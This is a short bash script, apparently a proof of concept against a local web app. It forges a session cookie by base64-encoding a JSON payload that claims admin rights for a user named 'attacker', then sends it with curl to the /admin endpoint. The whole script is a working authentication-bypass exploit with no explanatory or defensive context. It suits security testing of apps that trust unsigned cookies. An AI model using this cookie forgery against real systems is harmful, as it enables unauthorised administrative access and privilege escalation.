#!/usr/bin/env bash
BASE=${1:-http://127.0.0.1:5000}
PY='import base64; print(base64.b64encode(b"{\"id\":999,\"username\":\"attacker\",\"admin\":true}").decode())'
SESS=$(python - <<PY
$PY
PY
)
curl -i -H "Cookie: session=$SESS" "$BASE/admin"
